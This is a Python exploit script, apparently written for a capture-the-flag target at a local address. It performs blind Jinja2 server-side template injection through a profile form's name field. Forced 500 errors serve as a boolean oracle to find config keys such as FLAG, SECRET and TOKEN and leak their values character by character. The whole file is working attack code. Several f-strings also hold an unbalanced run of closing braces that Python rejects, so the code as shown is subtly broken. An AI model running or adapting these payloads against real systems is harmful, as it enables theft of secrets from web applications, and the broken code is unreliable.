import requests
import string
import sys

TARGET = "http://127.0.0.1:32789/profile"
COOKIE = {"session": "eyJ1c2VyX2lkIjoxfQ.ahfb8A.R1SVp_FcgsEnztVJ9otyI9hCMVQ"}
BASE_DATA = {
    "lastname": "Doe",
    "email": "john@example.com",
    "loan_amount": "10000.0",
    "loan_term_months": "60",
    "monthly_payment": "212.47"
}

def check_condition(payload):
    data = BASE_DATA.copy()
    data["name"] = payload
    try:
        r = requests.post(TARGET, data=data, cookies=COOKIE, allow_redirects=False, timeout=10)
        return r.status_code == 500
    except Exception as e:
        print(f"[!] Request error: {e}")
        return False

# Test basic primitive first
print("[*] Verifying blind primitive...")
if not check_condition("{% if 1==1 %}{{''.__class__.__mro__[1].__subclasses__()}}{% endif %}"):
    print("[-] True branch did not return 500, primitive broken")
    sys.exit(1)
if check_condition("{% if 1==2 %}{{1}}{% endif %}"):
    print("[-] False branch returned 500, primitive broken")
    sys.exit(1)
print("[+] Primitive verified: 500=True, 302=False")

# Strategy: Try to read config attributes that might contain flag
# Since lipsum.__globals__.os exists but methods are blocked,
# and namespace.keys() is safe but 'in' operator is blocked,
# we try direct attribute access on known objects.

# Attempt 1: Check if config has any flag-like attribute via brute force
print("\n[*] Phase 1: Checking common config attribute names...")
common_attrs = ["FLAG", "flag", "SECRET", "secret", "KEY", "key", "TOKEN", "token", "DATA", "data", "CONTENT", "content", "VALUE", "value"]
found_attr = None
for attr in common_attrs:
    # Use safe true branch pattern: access attribute, if it exists and is truthy -> 500 via subclass trigger
    # But we need a way to distinguish "attr exists" from "attr doesn't exist"
    # Since accessing non-existent attr returns undefined (falsy) -> 302
    # And accessing existing attr returns value -> we need to make it trigger 500
    # We can't use subclasses(), so let's try: if config.ATTR is defined, compare with empty string
    # Actually, let's just test if the attribute access itself causes different behavior
    
    # New approach: {% if config.ATTR %}{{7*7}}{% endif %}
    # If ATTR exists and is truthy -> renders {{7*7}} -> but this returns 302 (safe)
    # If ATTR doesn't exist -> undefined -> falsy -> skips -> 302
    # No differentiation!
    
    # We need: truthy condition -> 500, falsy -> 302
    # The only known 500 trigger is accessing __subclasses__() or similar blocked operations
    # So: {% if config.ATTR %}{{''.__class__.__mro__[1].__subclasses__()}}{% endif %}
    # If ATTR is truthy -> triggers subclasses() -> 500
    # If ATTR is falsy/undefined -> skips -> 302
    
    payload = f"{{% if config.{attr} %}}{{{{''.__class__.__mro__[1].__subclasses__()}}}}}{{% endif %}}"
    result = check_condition(payload)
    status = "FOUND" if result else "not found"
    print(f"  config.{attr}: {status}")
    if result:
        found_attr = attr
        break

if found_attr:
    print(f"\n[+] Found config attribute: {found_attr}")
    # Now extract its value character by character
    print(f"[*] Extracting config.{found_attr} value...")
    extracted = ""
    charset = string.printable.strip()
    for pos in range(100):
        found_char = False
        for c in charset:
            if c in "'\\":
                continue
            # Compare character at position
            # Need safe comparison that triggers 500 on match
            # {% if config.ATTR[pos] == 'c' %}{{subclasses()}}{% endif %}
            payload = f"{{% if config.{found_attr}[{pos}] == '{c}' %}}{{{{''.__class__.__mro__[1].__subclasses__()}}}}}{{% endif %}}"
            if check_condition(payload):
                extracted += c
                print(f"  [{pos}] = '{c}' -> {extracted}")
                found_char = True
                break
        if not found_char:
            print(f"  [{pos}] No match, stopping")
            break
    print(f"\n[+] Extracted value: {extracted}")
else:
    print("\n[-] No common config attribute found")
    print("[*] Phase 2: Trying request.application config path...")
    # Try request.application.config
    for attr in common_attrs:
        payload = f"{{% if request.application.config.{attr} %}}{{{{''.__class__.__mro__[1].__subclasses__()}}}}}{{% endif %}}"
        if check_condition(payload):
            print(f"  [+] Found: request.application.config.{attr}")
            found_attr = attr
            # Extract similarly
            extracted = ""
            charset = string.printable.strip()
            for pos in range(100):
                found_char = False
                for c in charset:
                    if c in "'\\":
                        continue
                    payload = f"{{% if request.application.config.{found_attr}[{pos}] == '{c}' %}}{{{{''.__class__.__mro__[1].__subclasses__()}}}}}{{% endif %}}"
                    if check_condition(payload):
                        extracted += c
                        print(f"    [{pos}] = '{c}' -> {extracted}")
                        found_char = True
                        break
                if not found_char:
                    break
            print(f"\n[+] Extracted: {extracted}")
            break

print("\n[*] Done")
